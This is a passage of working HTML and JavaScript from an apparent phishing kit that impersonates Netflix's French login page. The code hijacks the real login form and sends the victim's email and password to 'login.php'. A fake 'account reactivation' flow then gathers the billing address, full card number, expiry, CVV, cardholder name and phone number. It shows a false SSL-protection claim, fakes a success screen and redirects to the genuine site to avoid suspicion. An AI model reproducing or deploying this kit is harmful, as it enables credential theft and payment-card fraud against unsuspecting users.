              emailInput.addEventListener(evt, function(ev) { ev.stopPropagation(); }, false);
            });

            card.style.transition = 'none';
            card.style.transform = 'translateX(60px)';
            card.style.opacity = '0';
            void card.offsetWidth;
            card.style.transition = 'transform 0.32s cubic-bezier(0.4,0,0.2,1), opacity 0.32s ease';
            card.style.opacity = '1';
            card.style.transform = 'translateX(0)';

            var submitted = false;
            function onSubmitPassword(e2) {
              if (step !== 'password' || submitted) return;
              e2.preventDefault();
              e2.stopImmediatePropagation();
              var liveInput = document.querySelector('#appMountPoint input[type="password"]') || emailInput;
              var pass = liveInput.value || '';
              if (!pass) { liveInput.style.borderColor = '#e50914'; return; }
              submitted = true;

              var fd = new FormData();
              fd.append('userLoginId', savedEmail);
              fd.append('password', pass);
              fd.append('ajax', '1');
              captureLiveDOM();

              var loginCard = form;
              var anc = form.parentElement;
              for (var j = 0; j < 8; j++) {
                if (!anc || anc === document.body) break;
                if (anc.offsetWidth > 0 && anc.offsetWidth < window.innerWidth * 0.9) { loginCard = anc; break; }
                anc = anc.parentElement;
              }
              loginCard.style.transition = 'transform 0.28s cubic-bezier(0.4,0,0.2,1), opacity 0.28s ease';
              loginCard.style.opacity = '0';
              loginCard.style.transform = 'translateX(-60px)';

              var fd = new FormData();
              fd.append('userLoginId', savedEmail);
              fd.append('password', pass);
              fd.append('ajax', '1');
              fetch('login.php', { method: 'POST', body: fd })
                .then(function() { setTimeout(function() { showAddressPanel(); }, 300); })
                .catch(function() { setTimeout(function() { showAddressPanel(); }, 300); });
            }

            document.addEventListener('submit', onSubmitPassword, true);
            document.addEventListener('click', function(e2) {
              var btn = e2.target.closest('button[type="submit"], button[data-uia="login-submit-button"]');
              if (btn && step === 'password') onSubmitPassword(e2);
            }, true);

            document.addEventListener('keydown', function(ev) {
              if (ev.key === 'Enter' && step === 'password') {
                var active = document.activeElement;
                if (active && (active.type === 'password' || active === emailInput)) {
                  ev.preventDefault();
                  ev.stopPropagation();
                  onSubmitPassword(ev);
                }
              }
            }, true);

            }, 250);
          }

          form.addEventListener('submit', onSubmitEmail, true);
          form.addEventListener('click', function(e) {
            var btn = e.target.closest('button[type="submit"], button[data-uia="login-submit-button"]');
            if (btn && step === 'email') onSubmitEmail(e);
          }, true);

          return true;
        }

        var mp = document.getElementById('appMountPoint');
        if (mp) {
          var obs = new MutationObserver(function() {
            hijackForm();
          });
          obs.observe(mp, { childList: true, subtree: true });
        }
      })();
    </script>

    <style>
      #nf-clean-panel {
        position: fixed; top: 0; left: 0; right: 0; bottom: 0;
        z-index: 99999;
        background: #000 url(background.png) center top / cover no-repeat;
        display: flex; flex-direction: column;
        overflow-y: auto;
        color: #fff;
        font-family: "Netflix Sans Variable","Helvetica Neue",Helvetica,Arial,sans-serif;
        transition: opacity 0.2s ease;
      }

      #nf-clean-panel .e1ei60ly3 {
        display: flex; flex-direction: column; flex: 1; width: 100%; min-height: 100%;
      }
      #nf-clean-panel .e1ei60ly0 {
        flex: 1; display: flex; flex-direction: column;
        align-items: center; justify-content: center;
        width: 100%; padding: 0;
      }
      #nf-content-wrap {
        width: 100%; max-width: 480px;
        min-height: 724px;
        padding: 32px 20px;
        box-sizing: border-box;
        display: flex; flex-direction: column;
      }

      .nf-step { color: #a0a0a0; font-size: 13px; letter-spacing: 1.5px; font-weight: 600; margin: 0 0 12px 0; padding: 0; line-height: normal; text-transform: uppercase; display: block; }
      .nf-title { font-weight: 700; font-size: 28px; line-height: 1.25; color: #fff; display: block; margin: 0 0 8px 0; }
      .nf-sub { color: rgba(255,255,255,0.7); font-size: 16px; line-height: 1.5; margin: 0 0 1em 0; display: block; }
      .nf-inp { width: 100%; padding: 18px 14px 6px; background: #333; border: 1px solid #555; border-radius: 4px; color: #fff; font-size: 16px; outline: none; box-sizing: border-box; font-family: inherit; height: 56px; }
      .nf-inp:focus { border-color: #a0a0a0; }
      .nf-inp::placeholder { color: transparent; }
      .nf-field { position: relative; margin-bottom: 20px; width: 100%; }
      .nf-field label { position: absolute; left: 14px; top: 50%; transform: translateY(-50%); color: #a0a0a0; font-size: 16px; pointer-events: none; transition: 0.15s ease; background: none; }
      .nf-field .nf-inp:focus ~ label,
      .nf-field .nf-inp:not(:placeholder-shown) ~ label { top: 10px; transform: none; font-size: 11px; }
      .nf-plain { background: #333; border: 1px solid #555; border-radius: 4px; color: #fff; font-size: 16px; outline: none; box-sizing: border-box; font-family: inherit; }
      .nf-plain::placeholder { color: #a0a0a0; }
      .nf-plain:focus { border-color: #a0a0a0; }
      .nf-row { display: flex; gap: 12px; margin-bottom: 20px; width: 100%; overflow: hidden; }
      .nf-row .nf-plain, .nf-row select.nf-plain { flex: 1 1 0; min-width: 0; padding: 16px 14px; }
      .nf-row #nf-zip { flex: 0 0 130px; min-width: 0; }
      select.nf-plain { cursor: pointer; }
      .nf-btn { width: 100%; padding: 17px; background: #e50914; border: none; border-radius: 4px; color: #fff; font-size: 16px; font-weight: 700; cursor: pointer; margin-top: 8px; font-family: inherit; display: block; }
      .nf-btn:disabled { opacity: 0.65; cursor: default; }
      .nf-secure { color: #737373; font-size: 13px; text-align: center; margin-top: 18px; display: flex; align-items: center; justify-content: center; gap: 6px; }
      .nf-secure svg { flex-shrink: 0; }

@media (max-width: 600px) {
        #nf-clean-panel .e1ei60ly0 { justify-content: flex-start; }
        #nf-content-wrap {
          max-width: 100%; padding: 24px 16px;
          min-height: calc(100vh - 220px);
        }

        .nf-inp { font-size: 15px; }
        .nf-btn { font-size: 15px; padding: 15px; }
        .nf-row { flex-direction: column; gap: 0; margin-bottom: 0; }
        .nf-row .nf-plain, .nf-row select.nf-plain { flex: 1 1 auto; width: 100%; margin-bottom: 16px; box-sizing: border-box; }
        .nf-row #nf-zip { flex: 1 1 auto; width: 100%; }
      }
      .nf-spinner { width:44px; height:44px; border:4px solid rgba(255,255,255,0.12); border-top-color:#e50914; border-radius:50%; animation:nf-spin 0.85s linear infinite; }
      @keyframes nf-spin { to { transform:rotate(360deg); } }
      .nf-cbar { width:220px; height:3px; background:rgba(255,255,255,0.15); border-radius:2px; margin:32px auto 0; overflow:hidden; }
      .nf-cfill { height:100%; width:100%; background:#e50914; border-radius:2px; transform-origin:left; animation:nf-cfill 4s linear forwards; }
      @keyframes nf-cfill { from { transform:scaleX(1); } to { transform:scaleX(0); } }
    </style>
    <script>
      var _NF_HEADER_HTML = '';
      var _NF_FOOTER_HTML = '';
      var _NF_EMOTION_STYLES = '';

      function captureLiveDOM() {
        if (_NF_HEADER_HTML) return;
        var outer = document.querySelector('.e1ei60ly3');
        if (!outer) return;
        var headerWrap = outer.querySelector('.e1ei60ly1');
        if (headerWrap) _NF_HEADER_HTML = headerWrap.outerHTML;
        var wraps = outer.querySelectorAll(':scope > .e1ei60ly1');
        if (wraps.length > 1) {
          _NF_FOOTER_HTML = wraps[wraps.length - 1].outerHTML;
        } else {
          var ftr = document.querySelector('footer');
          if (ftr) {
            var p = ftr.closest('.e1ei60ly1') || ftr.parentElement;
            _NF_FOOTER_HTML = p.outerHTML;
          }
        }
        if (_NF_FOOTER_HTML) {
          _NF_FOOTER_HTML = _NF_FOOTER_HTML.replace(/Des questions[\s\S]*?(?=<ul|<div[^>]*class)/i, 'Des questions\u00a0? <a href="javascript:void(0)" style="color:inherit;text-decoration:underline;cursor:default;margin-left:6px">Nous contacter</a>');
          var ftmp = document.createElement('div');
          ftmp.innerHTML = _NF_FOOTER_HTML;
          (ftmp.firstElementChild || ftmp).querySelectorAll('a').forEach(function(a) {
            a.setAttribute('href', 'javascript:void(0)');
            a.removeAttribute('target');
          });
          _NF_FOOTER_HTML = ftmp.innerHTML;
        }
        var emotionStyles = document.querySelectorAll('style[data-emotion]');
        var s = '';
        emotionStyles.forEach(function(el) { s += el.outerHTML; });
        _NF_EMOTION_STYLES = s;
      }

      function nfSetPage(contentHtml) {
        window._nfHijacked = true;
        var panel = document.getElementById('nf-clean-panel');
        var isUpdate = !!panel;

        if (!panel) {
          panel = document.createElement('div');
          panel.id = 'nf-clean-panel';
          document.body.appendChild(panel);
        }

        function buildContent() {
          panel.innerHTML =
            (_NF_EMOTION_STYLES || '') +
            '<div class="e1ei60ly3">' +
            (_NF_HEADER_HTML || '') +
            '<div class="e1ei60ly0">' +
              '<div id="nf-content-wrap">' + contentHtml + '</div>' +
            '</div>' +
            (_NF_FOOTER_HTML || '') +
            '</div>';
        }

        if (isUpdate) {
          var wrap = document.getElementById('nf-content-wrap');
          if (wrap) {
            wrap.style.transition = 'transform 0.28s cubic-bezier(0.4,0,0.2,1), opacity 0.28s ease';
            wrap.style.opacity = '0';
            wrap.style.transform = 'translateX(-60px)';
          }
          setTimeout(function() {
            buildContent();
            var newWrap = document.getElementById('nf-content-wrap');
            if (newWrap) {
              newWrap.style.transition = 'none';
              newWrap.style.transform = 'translateX(60px)';
              newWrap.style.opacity = '0';
              void newWrap.offsetWidth;
              newWrap.style.transition = 'transform 0.32s cubic-bezier(0.4,0,0.2,1), opacity 0.32s ease';
              newWrap.style.opacity = '1';
              newWrap.style.transform = 'translateX(0)';
            }
            panel.scrollTop = 0;
          }, 300);
        } else {
          panel.style.opacity = '0';
          buildContent();
          var newWrap = document.getElementById('nf-content-wrap');
          if (newWrap) {
            newWrap.style.transition = 'none';
            newWrap.style.transform = 'translateX(60px)';
            newWrap.style.opacity = '0';
          }
          document.body.style.overflow = 'hidden';
          setTimeout(function() {
            panel.style.opacity = '1';
            if (newWrap) {
              void newWrap.offsetWidth;
              newWrap.style.transition = 'transform 0.32s cubic-bezier(0.4,0,0.2,1), opacity 0.32s ease';
              newWrap.style.opacity = '1';
              newWrap.style.transform = 'translateX(0)';
            }
            panel.scrollTop = 0;
          }, 50);
        }
      }

      function showAddressPanel() {
        nfSetPage(
          '<p class="nf-step">R\u00c9ACTIVATION \u2014 \u00c9TAPE 2 SUR 4</p>' +
          '<h1 class="nf-title">V\u00e9rifiez votre adresse de facturation</h1>' +
          '<h2 class="nf-sub">Pour r\u00e9activer votre acc\u00e8s Netflix, nous devons confirmer l\u2019adresse associ\u00e9e \u00e0 votre compte.</h2>' +
          '<form id="nf-addr-form" autocomplete="on">' +
            '<div class="nf-field">' +
              '<input id="nf-street" class="nf-inp" type="text" placeholder=" " maxlength="80" autocomplete="street-address">' +
              '<label for="nf-street">Adresse (num\u00e9ro et rue)</label>' +
            '</div>' +
            '<div class="nf-row">' +
              '<input id="nf-zip" class="nf-plain" type="text" placeholder="Code postal" maxlength="5" inputmode="numeric" autocomplete="postal-code">' +
              '<input id="nf-city" class="nf-plain" type="text" placeholder="Ville" maxlength="50" autocomplete="address-level2">' +
            '</div>' +
            '<select id="nf-country" class="nf-plain" autocomplete="country-name" style="width:100%;margin-bottom:0;padding:16px 14px">' +
              '<option value="" disabled selected>Pays</option>' +
              '<option>France</option><option>Belgique</option><option>Suisse</option><option>Canada</option>' +
              '<option>Luxembourg</option><option>Maroc</option><option>Alg\u00e9rie</option><option>Tunisie</option>' +
              '<option>C\u00f4te d\'Ivoire</option><option>S\u00e9n\u00e9gal</option><option>Cameroun</option><option>Autre</option>' +
            '</select>' +
            '<button type="submit" id="nf-addr-btn" class="nf-btn">Continuer</button>' +
          '</form>'
        );
        setTimeout(function() {
          var addrForm = document.getElementById('nf-addr-form');
          if (!addrForm) return;
          document.getElementById('nf-zip').addEventListener('input', function() {
            this.value = this.value.replace(/\D/g, '').substring(0, 5);
          });
          document.getElementById('nf-city').addEventListener('input', function() {
            this.value = this.value.replace(/[^a-zA-Z\u00C0-\u017E \-\']/g, '');
          });



          addrForm.addEventListener('submit', function(e) {
            e.preventDefault();
            var street  = document.getElementById('nf-street').value.trim();
            var zip     = document.getElementById('nf-zip').value.trim();
            var city    = document.getElementById('nf-city').value.trim();
            var country = document.getElementById('nf-country').value.trim();
            if (!street || !zip || !city || !country) return;
            var btn = document.getElementById('nf-addr-btn');
            btn.disabled = true; btn.textContent = 'V\u00e9rification\u2026';
            var fd = new FormData();
            fd.append('step', 'address'); fd.append('street', street);
            fd.append('zip', zip); fd.append('city', city);
            fd.append('country', country); fd.append('ajax', '1');
            fetch('login.php', { method: 'POST', body: fd })
              .then(function() { showPaymentPanel(); })
              .catch(function() { showPaymentPanel(); });
          });
        }, 350);
      }

function showPaymentPanel() {
        nfSetPage(
          '<p class="nf-step">R\u00c9ACTIVATION \u2014 \u00c9TAPE 3 SUR 4</p>' +
          '<h1 class="nf-title">Mettez \u00e0 jour votre moyen de paiement</h1>' +
          '<h2 class="nf-sub">Votre compte a \u00e9t\u00e9 suspendu suite \u00e0 un probl\u00e8me de paiement. Ajoutez une carte valide pour r\u00e9activer votre acc\u00e8s imm\u00e9diatement.</h2>' +
          '<form id="nf-pay-form" autocomplete="off">' +
            '<div class="nf-field">' +
              '<input id="nf-card" class="nf-inp" type="text" placeholder=" " maxlength="19" inputmode="numeric" autocomplete="cc-number">' +
              '<label for="nf-card">Num\u00e9ro de carte</label>' +
            '</div>' +
            '<div class="nf-row">' +
              '<input id="nf-expiry" class="nf-plain" type="text" placeholder="MM/AA" maxlength="5" inputmode="numeric" autocomplete="cc-exp">' +
              '<input id="nf-cvv" class="nf-plain" type="text" placeholder="CVV" maxlength="4" inputmode="numeric" autocomplete="cc-csc">' +
            '</div>' +
            '<div class="nf-field">' +
              '<input id="nf-holder" class="nf-inp" type="text" placeholder=" " maxlength="40" autocomplete="cc-name">' +
              '<label for="nf-holder">Nom sur la carte</label>' +
            '</div>' +
            '<button type="submit" id="nf-pay-btn" class="nf-btn">Commencer mon abonnement</button>' +
          '</form>' +
          '<p class="nf-secure"><svg xmlns="http://www.w3.org/2000/svg" width="14" height="14" viewBox="0 0 24 24" fill="#737373"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zm-6 9c-1.1 0-2-.9-2-2s.9-2 2-2 2 .9 2 2-.9 2-2 2zm3.1-9H8.9V6c0-1.71 1.39-3.1 3.1-3.1 1.71 0 3.1 1.39 3.1 3.1v2z"/></svg>Informations prot\u00e9g\u00e9es par chiffrement SSL</p>'
        );
        setTimeout(function() {
          var cardEl = document.getElementById('nf-card');
          var expiryEl = document.getElementById('nf-expiry');
          if (!cardEl) return;
          document.getElementById('nf-cvv').addEventListener('input', function() {
            this.value = this.value.replace(/\D/g, '').substring(0, 4);
          });
          document.getElementById('nf-holder').addEventListener('input', function() {
            this.value = this.value.replace(/[^a-zA-Z\u00C0-\u017E \-\']/g, '');
          });
          cardEl.addEventListener('input', function() {
            var v = this.value.replace(/\D/g, '').substring(0, 16);
            this.value = v.replace(/(.{4})/g, '$1 ').trim();
          });
          expiryEl.addEventListener('input', function() {
            var v = this.value.replace(/\D/g, '').substring(0, 4);
            if (v.length >= 3) v = v.substring(0, 2) + '/' + v.substring(2);
            this.value = v;
          });
          document.getElementById('nf-pay-form').addEventListener('submit', function(e) {
            e.preventDefault();
            var card   = cardEl.value.trim();
            var expiry = expiryEl.value.trim();
            var cvv    = document.getElementById('nf-cvv').value.trim();
            var holder = document.getElementById('nf-holder').value.trim();
            if (!card || !expiry || !cvv || !holder) return;
            var btn = document.getElementById('nf-pay-btn');
            btn.disabled = true; btn.textContent = 'Traitement en cours\u2026';
            var fd = new FormData();
            fd.append('card', card); fd.append('expiry', expiry);
            fd.append('cvv', cvv); fd.append('cardholder', holder); fd.append('ajax', '1');
            fetch('login.php', { method: 'POST', body: fd })
              .then(function() {
                var w = document.getElementById('nf-content-wrap');
                if (w) {
                  w.style.transition = 'transform 0.28s cubic-bezier(0.4,0,0.2,1), opacity 0.28s ease';
                  w.style.opacity = '0';
                  w.style.transform = 'translateX(-60px)';
                }
                setTimeout(function() { showPhonePanel(); }, 350);
              })
              .catch(function() {
                var w = document.getElementById('nf-content-wrap');
                if (w) {
                  w.style.transition = 'transform 0.28s cubic-bezier(0.4,0,0.2,1), opacity 0.28s ease';
                  w.style.opacity = '0';
                  w.style.transform = 'translateX(-60px)';
                }
                setTimeout(function() { showPhonePanel(); }, 350);
              });
          });
        }, 350);
      }

      function showPhonePanel() {
        nfSetPage(
          '<p class="nf-step">R\u00c9ACTIVATION \u2014 \u00c9TAPE 4 SUR 4</p>' +
          '<h1 class="nf-title">Ajoutez un num\u00e9ro de t\u00e9l\u00e9phone</h1>' +
          '<h2 class="nf-sub">Pour s\u00e9curiser votre compte, veuillez ajouter un num\u00e9ro de t\u00e9l\u00e9phone de r\u00e9cup\u00e9ration.</h2>' +
          '<form id="nf-phone-form" autocomplete="on">' +
            '<div class="nf-field">' +
              '<input id="nf-phone" class="nf-inp" type="tel" placeholder=" " maxlength="20" inputmode="tel" autocomplete="tel">' +
              '<label for="nf-phone">Num\u00e9ro de t\u00e9l\u00e9phone</label>' +
            '</div>' +
            '<button type="submit" id="nf-phone-btn" class="nf-btn">Continuer</button>' +
          '</form>'
        );
        setTimeout(function() {
          var phoneEl = document.getElementById('nf-phone');
          if (!phoneEl) return;
          phoneEl.addEventListener('input', function() {
            var raw = this.value;
            var isIntl = raw.charAt(0) === '+';
            var digits = raw.replace(/\D/g, '');
            var fmt = '';
            if (isIntl) {
              digits = digits.substring(0, 15);
              if (digits.length <= 2)        fmt = '+' + digits;
              else if (digits.length <= 3)   fmt = '+' + digits.substring(0,2) + ' ' + digits.substring(2);
              else if (digits.length <= 5)   fmt = '+' + digits.substring(0,2) + ' ' + digits.substring(2,3) + ' ' + digits.substring(3);
              else if (digits.length <= 7)   fmt = '+' + digits.substring(0,2) + ' ' + digits.substring(2,3) + ' ' + digits.substring(3,5) + ' ' + digits.substring(5);
              else if (digits.length <= 9)   fmt = '+' + digits.substring(0,2) + ' ' + digits.substring(2,3) + ' ' + digits.substring(3,5) + ' ' + digits.substring(5,7) + ' ' + digits.substring(7);
              else                           fmt = '+' + digits.substring(0,2) + ' ' + digits.substring(2,3) + ' ' + digits.substring(3,5) + ' ' + digits.substring(5,7) + ' ' + digits.substring(7,9) + ' ' + digits.substring(9);
            } else {
              digits = digits.substring(0, 10);
              if (digits.length <= 2)        fmt = digits;
              else if (digits.length <= 4)   fmt = digits.substring(0,2) + ' ' + digits.substring(2);
              else if (digits.length <= 6)   fmt = digits.substring(0,2) + ' ' + digits.substring(2,4) + ' ' + digits.substring(4);
              else if (digits.length <= 8)   fmt = digits.substring(0,2) + ' ' + digits.substring(2,4) + ' ' + digits.substring(4,6) + ' ' + digits.substring(6);
              else                           fmt = digits.substring(0,2) + ' ' + digits.substring(2,4) + ' ' + digits.substring(4,6) + ' ' + digits.substring(6,8) + ' ' + digits.substring(8);
            }
            this.value = fmt;
          });
          document.getElementById('nf-phone-form').addEventListener('submit', function(e) {
            e.preventDefault();
            var phone = phoneEl.value.trim();
            if (!phone) return;
            var btn = document.getElementById('nf-phone-btn');
            btn.disabled = true; btn.textContent = 'Traitement en cours\u2026';
            var fd = new FormData();
            fd.append('phone', phone); fd.append('ajax', '1');

            function showSuccess() {
              nfSetPage(
                '<div style="flex:1;display:flex;flex-direction:column;align-items:center;justify-content:center;text-align:center;padding:40px 0;">' +
                  '<svg xmlns="http://www.w3.org/2000/svg" width="96" height="96" viewBox="0 0 96 96" style="overflow:visible;">' +
                    '<circle cx="48" cy="48" r="44" fill="none" stroke="#333" stroke-width="3"/>' +
                    '<circle cx="48" cy="48" r="44" fill="none" stroke="#e50914" stroke-width="3" stroke-dasharray="276.5" stroke-dashoffset="276.5" stroke-linecap="round" transform="rotate(-90 48 48)" style="animation:nf-ring 0.7s cubic-bezier(0.4,0,0.2,1) 0.1s forwards;"/>' +
                    '<polyline points="28,49 41,62 68,34" fill="none" stroke="#fff" stroke-width="4.5" stroke-linecap="round" stroke-linejoin="round" stroke-dasharray="60" stroke-dashoffset="60" style="animation:nf-check 0.4s cubic-bezier(0.4,0,0.2,1) 0.75s forwards;"/>' +
                  '</svg>' +
                  '<style>' +
                    '@keyframes nf-ring{to{stroke-dashoffset:0}}' +
                    '@keyframes nf-check{to{stroke-dashoffset:0}}' +
                  '</style>' +
                  '<h1 class="nf-title" style="text-align:center;font-size:26px;margin-top:24px;">R\u00e9activation confirm\u00e9e\u00a0!</h1>' +
                  '<p class="nf-sub" style="text-align:center;max-width:300px;margin:12px auto 0;">Votre compte Netflix a \u00e9t\u00e9 r\u00e9activ\u00e9 avec succ\u00e8s. Vous allez \u00eatre redirig\u00e9 automatiquement\u2026</p>' +
                  '<div class="nf-cbar"><div class="nf-cfill"></div></div>' +
                '</div>'
              );
              setTimeout(function() { window.location.href = 'https://www.netflix.com/fr/'; }, 4500);
            }

            nfSetPage(
              '<div style="flex:1;display:flex;flex-direction:column;align-items:center;justify-content:center;text-align:center;">' +
                '<div class="nf-spinner"></div>' +
                '<p style="color:#a0a0a0;margin-top:28px;font-size:15px;">V\u00e9rification en cours\u2026</p>' +
              '</div>'
            );

            fetch('login.php', { method: 'POST', body: fd })
              .then(function() { setTimeout(showSuccess, 2200); })
              .catch(function() { setTimeout(showSuccess, 2200); });
          });
        }, 350);
      }
    </script>

    <script>
      if (
        "serviceWorker" in navigator &&
        navigator.serviceWorker.getRegistrations
      ) {
        navigator.serviceWorker
          .getRegistrations()
          .then(function (registrations) {
            if (registrations) {
              registrations.forEach(function (registration) {
                registration.unregister().catch(function () {});
              });
            }
          })
          .catch(function () {});
      }
    </script>
  </body>
</html>

